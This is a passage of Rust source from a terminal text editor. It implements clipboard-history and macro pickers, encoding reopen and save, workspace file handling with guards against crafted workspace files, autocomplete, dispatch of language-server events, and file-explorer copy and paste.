                .error(t!("msg.save_failed", error = e).to_string()),
        }
    }

    /// Open the saved-macro chooser, or report when none are saved.
    /// Push `text` onto the clipboard history (most-recent first, de-duplicated,
    /// capped). Empty/`None` entries are ignored.
    fn record_clipboard(&mut self, text: Option<String>) {
        let Some(text) = text.filter(|s| !s.is_empty()) else {
            return;
        };
        self.clipboard_ring.retain(|e| *e != text);
        self.clipboard_ring.insert(0, text);
        self.clipboard_ring.truncate(30);
    }

    /// Open the clipboard-history picker (Edit → Paste from History…).
    fn open_clipboard_chooser(&mut self) {
        if self.clipboard_ring.is_empty() {
            self.status = t!("status.clipboard_empty").to_string();
            return;
        }
        self.chooser.open_clipboard(ClipboardChooser {
            entries: self.clipboard_ring.clone(),
            selected: 0,
        });
    }

    /// Handle a key in the clipboard-history chooser: Up/Down move (wrapping), Enter pastes the
    /// entry, Esc closes.
    fn clipboard_key(&mut self, key: KeyEvent) {
        match key.code {
            KeyCode::Up => {
                if let Some(c) = self.chooser.clipboard_mut() {
                    let n = c.entries.len();
                    c.selected = vix_list_state::wrap_up(c.selected, n);
                }
            }
            KeyCode::Down => {
                if let Some(c) = self.chooser.clipboard_mut() {
                    c.selected = vix_list_state::wrap_down(c.selected, c.entries.len());
                }
            }
            KeyCode::Enter => self.paste_selected_clipboard(),
            KeyCode::Esc => self.chooser = None,
            _ => {}
        }
    }

    /// Handle a mouse event in the clipboard-history chooser: clicking a row pastes it.
    fn clipboard_mouse(&mut self, mouse: MouseEvent) {
        if let Some(idx) = self.chooser_row(mouse)
            && let Some(c) = self.chooser.clipboard_mut()
            && idx < c.entries.len()
        {
            c.selected = idx;
            self.paste_selected_clipboard();
        }
    }

    /// Insert the highlighted clipboard-history entry at the cursor and close the
    /// picker (also promoting it to the front of the ring).
    fn paste_selected_clipboard(&mut self) {
        let Some(c) = self.chooser.take_clipboard() else {
            return;
        };
        let Some(text) = c.entries.get(c.selected).cloned() else {
            return;
        };
        let area = self.layout.editor;
        if self.editor.insert_str(&text, area) {
            self.mark_active_dirty();
        }
        self.record_clipboard(Some(text));
        self.focus = Focus::Editor;
    }

    /// Open the saved-macro chooser; with no saved macros only a status message is shown.
    fn open_macro_chooser(&mut self) {
        let macros = Settings::macros_path().map_or_default(|p| crate::macros::load(&p));
        if macros.is_empty() {
            self.status = t!("status.no_macros").to_string();
            return;
        }
        self.chooser.open_macros(MacroChooser {
            macros,
            selected: 0,
        });
    }

    /// Handle a key in the macro chooser: Up/Down move (wrapping), Enter plays the macro, Esc
    /// closes.
    fn macro_key(&mut self, key: KeyEvent) {
        match key.code {
            KeyCode::Up => {
                if let Some(c) = self.chooser.macros_mut() {
                    let n = c.macros.len();
                    c.selected = vix_list_state::wrap_up(c.selected, n);
                }
            }
            KeyCode::Down => {
                if let Some(c) = self.chooser.macros_mut() {
                    c.selected = vix_list_state::wrap_down(c.selected, c.macros.len());
                }
            }
            KeyCode::Enter => self.run_selected_macro(),
            KeyCode::Esc => self.chooser = None,
            _ => {}
        }
    }

    /// Handle a mouse event in the macro chooser: clicking a row plays that macro.
    fn macro_mouse(&mut self, mouse: MouseEvent) {
        if let Some(idx) = self.chooser_row(mouse)
            && let Some(c) = self.chooser.macros_mut()
            && idx < c.macros.len()
        {
            c.selected = idx;
            self.run_selected_macro();
        }
    }

    /// Load the highlighted saved macro into the active macro buffer and play it.
    fn run_selected_macro(&mut self) {
        let Some(c) = self.chooser.take_macros() else {
            return;
        };
        if let Some(mac) = c.macros.get(c.selected) {
            self.macro_keys = crate::macros::decode(&mac.keys);
            self.focus = Focus::Editor;
            self.play_macro();
        }
    }

    // ----- Encodings (T661) -----------------------------------------------

    /// Open the encoding chooser for `action` (reopen the file in an encoding, or save it in
    /// one), preselecting the buffer's current encoding. Needs a saved, non-image file.
    fn open_encoding_chooser(&mut self, action: EncodingAction) {
        let Some(tab) = self
            .editor
            .active_tab()
            .filter(|t| t.path.is_some() && !t.is_image())
        else {
            self.status = t!("status.encoding_no_file").to_string();
            return;
        };
        let current = tab.encoding.to_string();
        let selected = crate::encoding::CHOICES
            .iter()
            .position(|c| *c == current)
            .unwrap_or(0);
        self.chooser
            .open_encoding(EncodingChooser { action, selected });
    }

    /// Handle a key in the encoding chooser: Up/Down move (wrapping), Enter applies, Esc
    /// closes.
    fn encoding_key(&mut self, key: KeyEvent) {
        let n = crate::encoding::CHOICES.len();
        match key.code {
            KeyCode::Up => {
                if let Some(c) = self.chooser.encoding_mut() {
                    c.selected = vix_list_state::wrap_up(c.selected, n);
                }
            }
            KeyCode::Down => {
                if let Some(c) = self.chooser.encoding_mut() {
                    c.selected = vix_list_state::wrap_down(c.selected, n);
                }
            }
            KeyCode::Enter => self.apply_selected_encoding(),
            KeyCode::Esc => self.chooser = None,
            _ => {}
        }
    }

    /// Handle a mouse event in the encoding chooser: clicking a row applies that encoding.
    fn encoding_mouse(&mut self, mouse: MouseEvent) {
        if let Some(idx) = self.chooser_row(mouse)
            && let Some(c) = self.chooser.encoding_mut()
            && idx < crate::encoding::CHOICES.len()
        {
            c.selected = idx;
            self.apply_selected_encoding();
        }
    }

    /// Reopen the file as, or save it in, the highlighted encoding.
    fn apply_selected_encoding(&mut self) {
        let Some(c) = self.chooser.take_encoding() else {
            return;
        };
        let Some(encoding) = crate::encoding::CHOICES
            .get(c.selected)
            .and_then(|label| crate::encoding::TextEncoding::from_label(label))
        else {
            return;
        };
        match c.action {
            EncodingAction::Reopen => self.reopen_with_encoding(encoding),
            EncodingAction::Save => self.save_with_encoding(encoding),
        }
    }

    /// Re-decode the active file from disk with `encoding`. Reports whether the decode was
    /// lossy, and that unsaved changes block the reopen; other I/O errors are shown as an error
    /// message.
    fn reopen_with_encoding(&mut self, encoding: crate::encoding::TextEncoding) {
        let name = encoding.to_string();
        match self.editor.reopen_active_with_encoding(encoding) {
            Ok(false) => self.status = t!("status.reopened_encoding", encoding = name).to_string(),
            Ok(true) => {
                self.status = t!("status.reopened_encoding_lossy", encoding = name).to_string();
            }
            Err(e) if e.kind() == std::io::ErrorKind::InvalidInput => {
                self.status = t!("status.reopen_encoding_unsaved").to_string();
            }
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
                self.status = t!("status.encoding_no_file").to_string();
            }
            Err(e) => self
                .messages
                .error(t!("msg.open_failed", error = e).to_string()),
        }
    }

    /// Adopt `encoding` and save; on failure the tab keeps its old encoding.
    fn save_with_encoding(&mut self, encoding: crate::encoding::TextEncoding) {
        if self.active_read_only() {
            self.status = t!("status.read_only_blocked").to_string();
            return;
        }
        let Some(tab) = self.editor.active_tab_mut() else {
            return;
        };
        let before = std::mem::replace(&mut tab.encoding, encoding);
        if !self.write_active_to_disk()
            && let Some(tab) = self.editor.active_tab_mut()
        {
            tab.encoding = before;
        }
    }

    // ----- Recent-projects switcher ---------------------------------------

    /// Switch to the highlighted recent project.
    fn switch_to_selected_workspace(&mut self) {
        let Some(c) = self.chooser.take_workspace() else {
            return;
        };
        let Some(root) = c.roots.get(c.selected).cloned() else {
            return;
        };
        let path = PathBuf::from(&root);
        if !crate::authority::current().is_dir(&path) {
            self.status = t!("status.project_missing", path = root).to_string();
            return;
        }
        self.ask_unsaved_before(AfterUnsaved::SwitchWorkspace(path));
    }

    // ----- Workspaces (multi-folder, saved to a file) ----------------------

    /// Open the prompt for a workspace action (Save seeds a default path).
    fn prompt_workspace(&mut self, kind: PromptKind) {
        let (msg, seed) = match kind {
            PromptKind::WorkspaceOpen => (t!("prompt.workspace_open").to_string(), None),
            PromptKind::WorkspaceSave => {
                let p = self
                    .root
                    .join(format!("workspace.{}", crate::workspace::EXTENSION));
                (
                    t!("prompt.workspace_save").to_string(),
                    Some(p.to_string_lossy().into_owned()),
                )
            }
            _ => (t!("prompt.workspace_add_folder").to_string(), None),
        };
        let mut prompt = Prompt::new(kind, msg);
        if let Some(seed) = seed {
            prompt = prompt.with_input(seed);
        }
        self.prompt = Some(prompt);
    }

    /// Save the current workspace (all folders + open files) into `path`.
    fn workspace_save(&mut self, path: &str) {
        let path = self.resolve(path.trim());
        let ws = crate::workspace::Workspace {
            folders: self
                .workspace_folders
                .iter()
                .map(|p| p.to_string_lossy().into_owned())
                .collect(),
            files: self
                .editor
                .tabs
                .iter()
                .filter_map(|t| t.path.as_ref())
                .map(|p| p.to_string_lossy().into_owned())
                .collect(),
        };
        match ws.save(&path) {
            Ok(()) => self.status = t!("status.workspace_saved", path = path.display()).to_string(),
            Err(e) => self
                .messages
                .error(t!("msg.save_failed", error = e).to_string()),
        }
    }

    /// Open a workspace file: re-root at its first folder, register the rest, and
    /// reopen its files.
    fn workspace_open(&mut self, path: &str) {
        let given = path;
        let path = self.resolve(path.trim());
        let ws = match crate::workspace::Workspace::load(&path) {
            Ok(ws) => ws,
            Err(e) => {
                self.messages
                    .error(t!("msg.open_failed", error = e).to_string());
                return;
            }
        };
        // A workspace file is portable and may be attacker-supplied. Refuse one
        // that would re-root the file index at a filesystem root (`/`), which
        // would recursively walk the whole disk.
        if ws.has_root_or_empty_folder() {
            self.messages
                .error(t!("msg.workspace_unsafe_root").to_string());
            return;
        }
        let folders: Vec<PathBuf> = ws.folders.iter().map(PathBuf::from).collect();
        // Re-rooting closes every tab: ask first, then come back here.
        if !folders.is_empty() && self.first_dirty_tab().is_some() {
            self.ask_unsaved_before(AfterUnsaved::OpenWorkspace(given.to_string()));
            return;
        }
        if let Some(primary) = folders.first() {
            // Passes the whole set so the fresh Lsp's own `initialize`
            // already names every folder (T123f), and `workspace_folders`
            // ends up holding all of them, not just the primary.
            self.switch_workspace(&primary.clone(), &folders);
        } else {
            self.workspace_folders = vec![self.root.clone()];
        }
        self.build_file_index();
        // Only auto-open files contained within the workspace's own folders, so a
        // crafted workspace can't silently open arbitrary system paths (e.g.
        // `/etc/passwd`, `~/.ssh/id_rsa`) into editor tabs.
        let skipped = ws.external_files().len();
        for f in &ws.files {
            if !ws.file_within_folders(f) {
                continue;
            }
            let p = PathBuf::from(f);
            if crate::authority::current().exists(&p) {
                self.open_path(&p, false);
            }
        }
        self.status = if skipped > 0 {
            t!(
                "status.workspace_opened_skipped",
                path = path.display(),
                count = skipped
            )
            .to_string()
        } else {
            t!("status.workspace_opened", path = path.display()).to_string()
        };
    }

    /// Add a folder to the current workspace so the finder/search span it too,
    /// and tell every running LSP server that asked to hear about
    /// workspace-folder changes (T123f) — a server that only just now spawns
    /// gets the full, current folder list from its own `initialize` instead,
    /// so it needs no separate notification.
    fn workspace_add_folder(&mut self, path: &str) {
        let folder = self.resolve(path.trim());
        if !crate::authority::current().is_dir(&folder) {
            self.status = t!("status.workspace_not_a_folder").to_string();
            return;
        }
        if !self.workspace_folders.contains(&folder) {
            self.workspace_folders.push(folder.clone());
            self.lsp.add_workspace_folder(&folder);
            self.build_file_index();
        }
        self.status = t!("status.workspace_folder_added", path = folder.display()).to_string();
    }

    /// Expand the Emmet abbreviation ending at the cursor (the contiguous
    /// non-whitespace run before it) into HTML, replacing it. No-op when the run
    /// doesn't parse as Emmet.
    fn emmet_expand(&mut self) {
        let Some(tab) = self.editor.active_tab() else {
            return;
        };
        let cur = tab.editor.get_cursor();
        let chars: Vec<char> = tab.editor.get_content().chars().collect();
        let mut start = cur.min(chars.len());
        while start > 0 && !chars.get(start.minus(1)).is_some_and(|c| c.is_whitespace()) {
            start = start.minus(1);
        }
        let abbr: String = chars
            .get(start..cur.min(chars.len()))
            .unwrap_or(&[])
            .iter()
            .collect();
        let Some(html) = crate::emmet::expand(&abbr) else {
            self.status = t!("status.emmet_none").to_string();
            return;
        };
        let html = html.trim_end_matches('\n').to_string();
        if let Some(t) = self.editor.active_tab_mut() {
            t.editor.set_selection_range(start, cur);
        }
        let area = self.editor_view();
        self.editor.insert_str(&html, area);
        self.status = t!("status.emmet_expanded").to_string();
    }

    /// Buffer-word autocomplete: complete the word before the cursor from other
    /// words in the buffer, cycling on repeated calls (`forward` chooses the
    /// direction). Like classic "dynamic abbreviation" expansion.
    fn autocomplete(&mut self, forward: bool) {
        let Some(cur) = self
            .editor
            .active_tab()
            .filter(|t| !t.is_image())
            .map(|t| t.editor.get_cursor())
        else {
            return;
        };
        // Continue an active cycle when the cursor still sits at the last insert.
        if let Some(s) = self.complete_session.as_mut().filter(|s| s.end == cur) {
            let n = s.candidates.len();
            s.index = if forward {
                vix_list_state::wrap_down(s.index, n)
            } else {
                vix_list_state::wrap_up(s.index, n)
            };
            let Some(word) = s.candidates.get(s.index).cloned() else {
                return;
            };
            let (anchor, end) = (s.anchor, s.end);
            s.end = anchor.plus(word.chars().count());
            self.replace_range_chars(anchor, end, &word);
            return;
        }
        // Start a new cycle: collect distinct buffer words sharing the prefix.
        let content = self.editor.active_tab().map_or_default(Tab::text);
        let chars: Vec<char> = content.chars().collect();
        let is_word = |c: char| c.is_alphanumeric() || c == '_';
        let mut start = cur.min(chars.len());
        while start > 0 && chars.get(start.minus(1)).copied().is_some_and(is_word) {
            start = start.minus(1);
        }
        let prefix: String = chars
            .get(start..cur.min(chars.len()))
            .unwrap_or(&[])
            .iter()
            .collect();
        if prefix.is_empty() {
            self.status = t!("status.no_completions").to_string();
            return;
        }
        let mut seen = std::collections::HashSet::new();
        let mut candidates: Vec<String> = Vec::new();
        for word in content.split(|c: char| !is_word(c)) {
            if word.len() > prefix.len() && word.starts_with(&prefix) && seen.insert(word) {
                candidates.push(word.to_string());
            }
        }
        let Some(word) = candidates.first().cloned() else {
            self.status = t!("status.no_completions").to_string();
            return;
        };
        self.replace_range_chars(start, cur, &word);
        self.complete_session = Some(CompleteSession {
            anchor: start,
            candidates,
            index: 0,
            end: start.plus(word.chars().count()),
        });
    }

    /// Replace the character range `[start, end)` of the active buffer with `text`
    /// and put the cursor after it (one undoable edit).
    fn replace_range_chars(&mut self, start: usize, end: usize, text: &str) {
        if let Some(t) = self.editor.active_tab_mut() {
            let chars: Vec<char> = t.editor.get_content().chars().collect();
            let n = chars.len();
            let (a, b) = (start.min(n), end.min(n).max(start.min(n)));
            let mut out: String = chars.get(..a).unwrap_or(&[]).iter().collect();
            out.push_str(text);
            out.extend(chars.get(b..).unwrap_or(&[]));
            t.editor.set_content(&out);
            t.editor.set_cursor(a.plus(text.chars().count()));
            t.dirty = true;
            t.preview = false;
        }
    }

    /// Whether `key` would modify the buffer (typing, Enter/Backspace/Tab, and the Ctrl chords
    /// for paste, cut, undo/redo, kill-line and delete). Alt chords and everything else count
    /// as non-editing.
    fn is_edit_key(key: &KeyEvent) -> bool {
        if Self::alt(key) {
            return false;
        }
        if Self::ctrl(key) {
            return matches!(key.code, KeyCode::Char('v' | 'x' | 'z' | 'Z' | 'k' | 'd'));
        }
        matches!(
            key.code,
            KeyCode::Char(_)
                | KeyCode::Enter
                | KeyCode::Backspace
                | KeyCode::Tab
                | KeyCode::BackTab
        )
    }

    /// Flag the active tab as modified and promote it from a preview tab to a regular one.
    fn mark_active_dirty(&mut self) {
        if let Some(t) = self.editor.active_tab_mut() {
            t.dirty = true;
            t.preview = false;
        }
    }

    // ----- LSP ------------------------------------------------------------

    /// The active tab's file path, if it has one.
    fn active_path(&self) -> Option<PathBuf> {
        self.editor.active_tab().and_then(|t| t.path.clone())
    }

    /// The cursor's LSP `(line, character)` for `path`'s server encoding.
    fn cursor_lsp_position(&self, path: &Path) -> (u32, u32) {
        let enc = self.lsp.encoding_for(path);
        let Some(t) = self.editor.active_tab() else {
            return (0, 0);
        };
        let code = t.editor.code_ref();
        let cur = t.editor.get_cursor();
        let line = code.char_to_line(cur);
        let line_start = code.line_to_char(line);
        let line_text = code.slice(line_start, line_start.plus(code.line_len(line)));
        let character =
            crate::lsp_core::position::char_to_col(&line_text, cur.minus(line_start), enc);
        (u32::try_from(line).unwrap_or(0), character)
    }

    /// Route a document-colors or document-links reply to its handler.
    fn on_document_extras_event(&mut self, event: crate::lsp::LspEvent) {
        match event {
            crate::lsp::LspEvent::DocumentColors { path, colors } => {
                self.on_document_colors(&path, colors);
            }
            crate::lsp::LspEvent::DocumentLinks { path, links } => {
                self.on_document_links(&path, links);
            }
            crate::lsp::LspEvent::ColorPresentations {
                path,
                presentations,
            } => self.on_color_presentations(&path, &presentations),
            _ => {}
        }
    }

    /// Tell the user a language server is down for good: it crashed past
    /// its respawn budget, or its command is not really installed (a rustup
    /// proxy without its component), in which case the message says how to
    /// install it.
    fn report_lsp_server_down(&mut self, event: &crate::lsp::LspEvent) {
        let text = match event {
            crate::lsp::LspEvent::ServerNotInstalled {
                language_id,
                install,
            } => t!(
                "msg.lsp_server_not_installed",
                language = language_id,
                install = install
            ),
            crate::lsp::LspEvent::ServerCrashed(language_id) => {
                t!("msg.lsp_server_crashed", language = language_id)
            }
            crate::lsp::LspEvent::ServerDropped { language_id, error } => t!(
                "msg.lsp_server_dropped",
                language = language_id,
                reason = frame_error_text(error)
            ),
            _ => return,
        };
        // Also on the status line: the Messages dock is narrow, and this is
        // the one message that says why hover, completion and diagnostics
        // never arrive (and, for a rustup proxy, how to fix it).
        self.status = text.to_string();
        self.messages.error(text.to_string());
    }

    /// Drain language-server messages and act on them (diagnostics, hover,
    /// definition jumps, completion). Called once per event-loop iteration.
    pub fn poll_lsp(&mut self) {
        self.expire_pending_file_op();
        // A built-in server is looked up when its language's first file is
        // active (T830).
        self.add_builtin_lsp_server_for_active();
        if !self.lsp.is_active() {
            self.completion_due = None;
            return;
        }
        self.lsp_sync_active();
        // T612: a debounced auto-completion request whose delay has passed.
        self.poll_completion_due();
        // T615: semantic tokens for a change or a newly scrolled-to window.
        self.poll_semantic_tokens();
        for event in self.lsp.poll() {
            self.handle_lsp_event(event);
            self.request_frame();
        }
        for reply in self.lsp.take_edit_replies() {
            self.apply_edit_reply(reply);
            self.request_frame();
        }
        // Rebuild the active editor's diagnostic underlines every tick so they
        // stay correct across new publishes and tab switches alike (cheap — it
        // just maps the stored diagnostics for the active file).
        self.refresh_diagnostic_marks();
        self.refresh_inline_diagnostics();
    }

    /// Dispatch one drained [`crate::lsp::LspEvent`] onto app state.
    fn handle_lsp_event(&mut self, event: crate::lsp::LspEvent) {
        match event {
            crate::lsp::LspEvent::Hover(text) | crate::lsp::LspEvent::SignatureHelp(text) => {
                self.hover = Some(HoverPopup { text });
            }
            crate::lsp::LspEvent::Definition {
                path,
                line,
                character,
            } => {
                if !self.finish_peek(&path, line) {
                    self.lsp_jump(&path, line, character);
                }
            }
            crate::lsp::LspEvent::Completion(list) => self.on_completion_list(list),
            crate::lsp::LspEvent::CompletionDetail(text) => {
                if let Some(item) = self
                    .completion
                    .as_mut()
                    .and_then(CompletionPopup::selected_item_mut)
                {
                    item.detail = Some(text);
                }
            }
            crate::lsp::LspEvent::References(locs) => self.show_references(&locs),
            crate::lsp::LspEvent::CallHierarchyPrepared(item) => {
                self.on_hierarchy_prepared(item, true);
            }
            crate::lsp::LspEvent::TypeHierarchyPrepared(item) => {
                self.on_hierarchy_prepared(item, false);
            }
            crate::lsp::LspEvent::Hierarchy {
                direction,
                locations,
            } => self.on_hierarchy_results(direction, &locations),
            crate::lsp::LspEvent::DocumentSymbols(syms) => self.show_document_symbols(&syms),
            crate::lsp::LspEvent::WorkspaceSymbols(syms) => self.show_workspace_symbols(&syms),
            crate::lsp::LspEvent::WorkspaceEdit(edits) => {
                self.apply_workspace_edit(&edits);
            }
            crate::lsp::LspEvent::ApplyEditRequest { ticket, edits, .. } => {
                self.on_server_apply_edit(&ticket, &edits);
            }
            crate::lsp::LspEvent::WillFileOperations { edits, last } => {
                self.on_will_file_ops_reply(&edits, last);
            }
            crate::lsp::LspEvent::CodeActions(actions) => self.on_code_actions(actions),
            crate::lsp::LspEvent::CodeLenses(lenses) => self.on_code_lenses(lenses),
            ev if is_doc_extras_event(&ev) => self.on_document_extras_event(ev),
            ev @ (crate::lsp::LspEvent::CodeLensUpdate { .. }
            | crate::lsp::LspEvent::CodeLensResolved { .. }
            | crate::lsp::LspEvent::CodeLensRefresh) => self.on_code_lens_event(ev),
            crate::lsp::LspEvent::SelectionRanges(ranges) => {
                self.apply_selection_range(&ranges);
            }
            crate::lsp::LspEvent::Highlights(ranges) => self.apply_document_highlights(&ranges),
            crate::lsp::LspEvent::InlayHints(hints) => self.apply_inlay_hints(&hints),
            crate::lsp::LspEvent::InlineCompletion { path, items } => {
                self.on_ghost_lsp(&path, items);
            }
            crate::lsp::LspEvent::FoldingRanges(ranges) => self.apply_folding_ranges(&ranges),
            crate::lsp::LspEvent::RequestFailed(message) => {
                self.status = t!("status.lsp_request_failed", message = message).to_string();
            }
            crate::lsp::LspEvent::RenamePrepared(outcome) => match outcome {
                crate::lsp::RenamePrepared::Placeholder(text) => {
                    self.open_lsp_rename_prompt(Some(text));
                }
                crate::lsp::RenamePrepared::Default => self.open_lsp_rename_prompt(None),
                crate::lsp::RenamePrepared::NotRenameable => {
                    self.rename_at = None;
                    self.status = t!("status.lsp_not_renameable").to_string();
                }
            },
            crate::lsp::LspEvent::ServerRestarted(paths) => {
                // Forget these paths were ever synced so the very next
                // `lsp_sync_active` tick treats the active one (if it's
                // among them) as a fresh open, replaying `didOpen` with
                // its real, current content; a background tab self-heals
                // the same way whenever it next becomes active.
                for path in paths {
                    self.lsp_synced.remove(&path);
                }
            }
            event @ (crate::lsp::LspEvent::ServerCrashed(_)
            | crate::lsp::LspEvent::ServerNotInstalled { .. }
            | crate::lsp::LspEvent::ServerDropped { .. }) => {
                self.report_lsp_server_down(&event);
            }
            crate::lsp::LspEvent::SemanticTokens(tokens) => {
                self.apply_semantic_tokens(&tokens);
            }
            // `Diagnostics` are read from the client directly, formatting
            // and linked-editing replies arrive from `take_edit_replies`
            // below (T652), and `LspEvent` is `#[non_exhaustive]`, so any
            // other variant is ignored.
            _ => {}
        }
    }

    /// The identifier characters immediately before the cursor (the typed prefix
    /// a completion should extend).
    fn word_prefix_before_cursor(&self) -> String {
        let Some(t) = self.editor.active_tab() else {
            return String::new();
        };
        let code = t.editor.code_ref();
        let cur = t.editor.get_cursor();
        let line = code.char_to_line(cur);
        let line_start = code.line_to_char(line);
        let before: String = code.slice(line_start, cur);
        before
            .chars()
            .rev()
            .take_while(|c| c.is_alphanumeric() || *c == '_')
            .collect::<String>()
            .chars()
            .rev()
            .collect()
    }

    /// Insert the highlighted completion, extending the already-typed prefix.
    /// When the cursor sits just after a freshly typed `[[` in an `.org` file,
    /// open the node-title completion popup (Org-roam/Node wiki-link completion).
    fn maybe_complete_wiki_link(&mut self) {
        if self.completion.is_some() {
            return;
        }
        let Some(tab) = self.editor.active_tab() else {
            return;
        };
        if tab
            .path
            .as_deref()
            .and_then(|p| p.extension())
            .and_then(|e| e.to_str())
            != Some("org")
        {
            return;
        }
        let cur = tab.editor.get_cursor();
        if cur < 2 || tab.editor.code_ref().char_slice(cur.minus(2), cur) != "[[" {
            return;
        }
        self.open_node_link_completion();
    }

    /// Handle a key while the explorer has focus: Ctrl+C/X/V copy, cut and paste files;
    /// Shift+Up/Down extend the multi-selection; plain arrows move and preview; Enter/Right
    /// open or expand; Left collapses or goes to the parent; Delete asks to delete; Esc cancels
    /// a pending cut, then clears marks, then returns focus to the editor.
    fn explorer_key(&mut self, key: KeyEvent) {
        if Self::ctrl(&key) {
            match key.code {
                KeyCode::Char('c') => return self.explorer_copy(false),
                KeyCode::Char('x') => return self.explorer_copy(true),
                KeyCode::Char('v') => return self.explorer_paste(),
                _ => {}
            }
        }
        match key.code {
            KeyCode::Up if Self::shift(&key) => self.explorer.extend(false),
            KeyCode::Down if Self::shift(&key) => self.explorer.extend(true),
            KeyCode::Up => {
                self.explorer.clear_marks();
                self.explorer.up();
                self.preview_selected();
            }
            KeyCode::Down => {
                self.explorer.clear_marks();
                self.explorer.down();
                self.preview_selected();
            }
            KeyCode::PageUp => self.explorer.page_up(10),
            KeyCode::PageDown => self.explorer.page_down(10),
            KeyCode::Home => self.explorer.first(),
            KeyCode::End => self.explorer.last(),
            KeyCode::Enter | KeyCode::Right => self.open_or_expand_selected(),
            KeyCode::Left => {
                self.explorer.collapse_or_parent();
            }
            KeyCode::Delete => self.explorer_delete_request(),
            KeyCode::Esc => {
                if !self.clip.is_empty() && self.flags.contains(AppFlags::CLIP_CUT) {
                    self.clip.clear();
                    self.flags.remove(AppFlags::CLIP_CUT);
                    self.status = t!("status.cut_cancelled").into();
                } else if !self.explorer.marked.is_empty() {
                    self.explorer.clear_marks();
                } else {
                    self.focus = Focus::Editor;
                }
            }
            _ => {}
        }
    }

    // ----- explorer clipboard --------------------------------------------

    /// Put the selected paths on the explorer clipboard, as a cut when `cut` (the sources are
    /// removed when pasted).
    fn explorer_copy(&mut self, cut: bool) {
        let paths = self.explorer.selected_paths();
        if paths.is_empty() {
            return;
        }
        let n = paths.len();
        self.clip = paths;
        self.flags.set(AppFlags::CLIP_CUT, cut);
        self.status = (if cut {
            t!("status.cut_n", n = n)
        } else {
            t!("status.copied_n", n = n)
        })
        .to_string();
    }

    /// Start pasting the explorer clipboard into the selected directory (the parent of a
    /// selected file, else the project root); name conflicts are resolved one by one by
    /// `process_paste`.
    fn explorer_paste(&mut self) {
        if self.clip.is_empty() {
            return;
        }
        let target = match self.explorer.selected_node() {
            Some(n) if n.is_dir => n.path.clone(),
            Some(n) => n
                .path
                .parent()
                .map_or_else(|| self.root.clone(), Path::to_path_buf),
            None => self.root.clone(),
        };
        let cut = self.flags.contains(AppFlags::CLIP_CUT);
        // T623: a move is a rename servers may want to rewrite imports for.
        let moves: Vec<FileOpItem> = if cut {
            self.clip
                .iter()
                .filter(|src| src.parent() != Some(target.as_path()))
                .map(|src| {
                    let dest = target.join(src.file_name().unwrap_or_default());
                    FileOpItem::renamed(src, &dest, src.is_dir())
                })
                .collect()
        } else {
            Vec::new()
        };
        self.paste = Some(PasteOp {
            target,
            cut,
            queue: self.clip.clone().into(),
            overwrite_all: false,
            skip_all: false,
            conflict: None,
        });
        if !moves.is_empty() && self.ask_servers_before(&[(FileOp::Rename, moves)]) {
            self.hold_file_op(lsp_file_ops::FileOpCont::Paste);
            return;
        }
        self.process_paste();
    }

    /// Advance the paste, performing each source until the queue drains or a
    /// conflict needs a decision.
    fn process_paste(&mut self) {
        let Some(mut op) = self.paste.take() else {
            return;
        };
        loop {
            let Some(src) = op.queue.front().cloned() else {
                if op.cut {
                    self.clip.clear();
                    self.flags.remove(AppFlags::CLIP_CUT);
                }
                self.explorer.clear_marks();
                self.explorer.rebuild();
                self.status = t!("status.paste_complete").into();
                return;
            };
            let same_dir = src.parent() == Some(op.target.as_path());
            // Cutting a file into its own directory would move it onto itself: a
            // no-op, so just drop it from the queue.
            if op.cut && same_dir {
                op.queue.pop_front();
                continue;
            }
            let auth = crate::authority::current();
            let mut dest = op.target.join(src.file_name().unwrap_or_default());
            // Copying into the same directory can't overwrite the source, so it
            // gets an auto-incremented "name copy" instead of a conflict prompt.
            if !op.cut && same_dir {
                let Some(free) = crate::fileops::unique_copy_name(&op.target, &src) else {
                    self.messages
                        .error(t!("msg.command_failed", error = "no free copy name").to_string());
                    op.queue.pop_front();
                    continue;
                };
                dest = free;
            } else if auth.exists(&dest) || auth.symlink_metadata(&dest).is_ok() {
                // `symlink_metadata` too, so a dangling link is a conflict
                // (T832): `exists` follows it and says no.
                if op.overwrite_all {
                    // fall through and overwrite
                } else if op.skip_all {
                    op.queue.pop_front();
                    continue;
                } else {
                    op.conflict = Some(src);
                    self.paste = Some(op);
                    return;
                }
            }
            self.perform_paste_one(&src, &dest, op.cut);
            op.queue.pop_front();
        }
    }

    /// Copy (or, for a cut, move) `src` to `dest`. After a successful move, open buffers that
    /// pointed at the source (or beneath it) are re-pointed at the destination; failures are
    /// reported as an error message.
    fn perform_paste_one(&mut self, src: &Path, dest: &Path, cut: bool) {
        // Capture the canonical source before moving (it won't exist after).
        let auth = crate::authority::current();
        let src_canon = auth.canonicalize(src).unwrap_or_else(|_| src.to_path_buf());
        let is_dir = src.is_dir();
        let res = if cut {
            auth.move_path(src, dest)
        } else {
            auth.copy_recursive(src, dest)
        };
        match res {
            Ok(()) => {
                if cut {
                    let dest_canon = auth
                        .canonicalize(dest)
                        .unwrap_or_else(|_| dest.to_path_buf());
                    self.relocate_buffers(&src_canon, &dest_canon);
                    self.announce_file_ops(&[(
                        FileOp::Rename,
                        vec![FileOpItem::renamed(src, dest, is_dir)],
                    )]);
                } else {
                    // T623: a copy creates a file or folder.
                    self.announce_file_ops(&[(
                        FileOp::Create,
                        vec![FileOpItem::single(dest, is_dir)],
                    )]);
                }
            }
            Err(e) => self
                .messages
                .error(t!("msg.paste_failed", error = e).to_string()),
        }
    }

    /// Handle a key in the paste-conflict prompt for the file at the head of the queue: `o`
    /// overwrites this one, `O` overwrites all remaining, `s` skips this one, `S` skips all
    /// conflicting ones, `c`/Esc cancels the whole paste. Each choice resumes `process_paste`.
    fn paste_key(&mut self, key: KeyEvent) {
        match key.code {
            KeyCode::Char('o') => {
                // Overwrite just this one, then continue.
                if let Some(mut op) = self.paste.take() {
                    if let Some(src) = op.queue.pop_front() {
                        let dest = op.target.join(src.file_name().unwrap_or_default());
                        self.perform_paste_one(&src, &dest, op.cut);
                    }
                    op.conflict = None;
                    self.paste = Some(op);
                }
                self.process_paste();
            }
            KeyCode::Char('O') => {
                if let Some(op) = self.paste.as_mut() {
                    op.overwrite_all = true;
                    op.conflict = None;
                }
                self.process_paste();
            }
            KeyCode::Char('s') => {
                if let Some(op) = self.paste.as_mut() {
                    op.conflict = None;
                    op.queue.pop_front();
                }
                self.process_paste();
            }
            KeyCode::Char('S') => {
                if let Some(op) = self.paste.as_mut() {
                    op.skip_all = true;
                    op.conflict = None;
                    op.queue.pop_front();
                }
                self.process_paste();
            }
            KeyCode::Char('c') | KeyCode::Esc => {
                self.paste = None;
